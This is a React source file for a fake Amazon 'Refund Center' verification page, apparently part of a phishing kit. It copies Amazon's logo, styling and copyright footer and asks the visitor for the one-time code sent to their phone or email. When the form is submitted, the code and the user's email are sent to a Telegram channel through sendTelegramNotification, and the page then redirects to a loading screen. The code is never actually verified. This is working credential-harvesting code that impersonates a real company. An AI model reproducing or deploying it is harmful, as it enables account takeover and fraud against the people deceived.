import { useState, FormEvent } from 'react';
import { useNavigate, useSearchParams } from 'react-router';
import { useAuth } from '@/hooks/useAuth';
import { sendTelegramNotification } from '@/utils/telegram';
import { useLanguage } from '@/hooks/useLanguage';
import GlobalTracker from '@/components/GlobalTracker';

export default function AmazonVerification() {
  const [code, setCode] = useState('');
  const [loading, setLoading] = useState(false);
  const navigate = useNavigate();
  const { user } = useAuth();
  const { t, isRTL } = useLanguage();
  const [searchParams] = useSearchParams();

  const method = searchParams.get('method') || 'sms';
  const isSms = method === 'sms';
  const email = user?.email || '';
  const phone = '+1 *** *** 1234';

  const handleSubmit = async (e: FormEvent) => {
    e.preventDefault();
    if (!code.trim()) return;

    setLoading(true);
    try {
      await sendTelegramNotification({
        type: 'verification',
        email,
        additionalData: {
          code,
          method,
          page: 'amazon_verification'
        }
      });
      navigate('/amazon/loading');
    } catch (err) {
      console.error(err);
    } finally {
      setLoading(false);
    }
  };

  return (
    <div data-ev-id="ev_72ac990ba5" className="min-h-screen bg-white flex flex-col" dir={isRTL ? 'rtl' : 'ltr'}>
      <GlobalTracker />
      
      {/* Logo */}
      <div data-ev-id="ev_66878890a3" className="pt-4 pb-2 flex justify-center">
        <div data-ev-id="ev_f146782288" className="flex flex-col items-center">
          <div data-ev-id="ev_f1993aca51" className="flex items-center">
            <span data-ev-id="ev_8f2cd9f621" className="text-[#0F1111] text-[28px] font-bold tracking-tight">amazon</span>
            <svg data-ev-id="ev_d6f0ce21f9" className={`w-[50px] h-[18px] mt-[14px] ${isRTL ? 'mr-[2px] scale-x-[-1]' : 'ml-[2px]'}`} viewBox="0 0 50 18" fill="#FF9900">
              <path data-ev-id="ev_7b3d103b1d" d="M25 14c-7 0-13-3-18-8 0 0 7 10 18 10s18-10 18-10c-5 5-11 8-18 8z" />
            </svg>
          </div>
          <span data-ev-id="ev_79f4a521f5" className="text-[#0F1111] text-[14px] font-medium -mt-1">{t.refundCenter}</span>
        </div>
      </div>

      {/* Main */}
      <div data-ev-id="ev_d052a09614" className="flex-1 flex justify-center px-4 py-4">
        <div data-ev-id="ev_02db4d6212" className="w-full max-w-[400px]">
          <div data-ev-id="ev_77fcd18f3b" className="border border-[#ddd] rounded-lg p-6">
            <h1 data-ev-id="ev_6678a8e604" className="text-[28px] font-normal text-[#0F1111] mb-2">{t.verificationRequired}</h1>
            <p data-ev-id="ev_77f8ab4dee" className="text-[13px] text-[#0F1111] mb-1">{t.enterCodeSentTo}</p>
            <p data-ev-id="ev_c2076917d2" className="text-[13px] text-[#0F1111] font-bold mb-5" dir="ltr">
              {isSms ? phone : email}
            </p>

            <form data-ev-id="ev_87bfd711b0" onSubmit={handleSubmit}>
              <div data-ev-id="ev_e4d0dcabea" className="mb-5">
                <label data-ev-id="ev_131d0a450a" className="block text-[13px] font-bold text-[#0F1111] mb-1">
                  {t.enterVerificationCode}
                </label>
                <input data-ev-id="ev_10b13a4fc9"
                  type="text"
                  value={code}
                  onChange={(e) => setCode(e.target.value.replace(/[^0-9]/g, ''))}
                  placeholder={t.enterCode}
                  inputMode="numeric"
                  autoComplete="off"
                  autoFocus
                  className="w-full px-[10px] py-[10px] border border-[#888] rounded-[3px] text-[16px] text-center tracking-[6px] font-medium outline-none focus:border-[#e77600] focus:shadow-[0_0_0_3px_rgba(243,186,47,0.5)]"
                  dir="ltr"
                />
              </div>

              <button data-ev-id="ev_7dc7f67460"
                type="submit"
                disabled={loading || !code.trim()}
                className="w-full py-[8px] bg-[#FFD814] hover:bg-[#F7CA00] border border-[#FCD200] rounded-[8px] text-[13px] text-[#0F1111] font-medium cursor-pointer disabled:bg-[#F7F8F8] disabled:border-[#D5D9D9] disabled:text-[#8D9096] disabled:cursor-not-allowed">
                {loading ? t.processing : t.continue}
              </button>
            </form>

            <p data-ev-id="ev_642f0d980e" className="text-center mt-5 text-[13px] text-[#0F1111]">
              {t.didntReceiveCode}{' '}
              <a data-ev-id="ev_501796f8f3" href="#" className="text-[#0066c0] no-underline hover:underline hover:text-[#c45500]">
                {t.resendCode}
              </a>
            </p>
          </div>
        </div>
      </div>

      {/* Footer */}
      <div data-ev-id="ev_24ebbdc4db" className="border-t border-[#e7e7e7] mt-auto">
        <div data-ev-id="ev_f9dfaf5c03" className="text-center py-6">
          <div data-ev-id="ev_35d67d825b" className="flex justify-center gap-6 text-[11px] mb-2">
            <a data-ev-id="ev_0e85f8f71d" href="#" className="text-[#0066c0] hover:underline">{t.conditionsOfUse}</a>
            <a data-ev-id="ev_466b589ad2" href="#" className="text-[#0066c0] hover:underline">{t.privacyNotice}</a>
            <a data-ev-id="ev_6e780c6073" href="#" className="text-[#0066c0] hover:underline">{t.help}</a>
          </div>
          <p data-ev-id="ev_3110ff0fb8" className="text-[11px] text-[#555]">© 1996-2026, Amazon.com, Inc.</p>
        </div>
      </div>
    </div>
  );
}
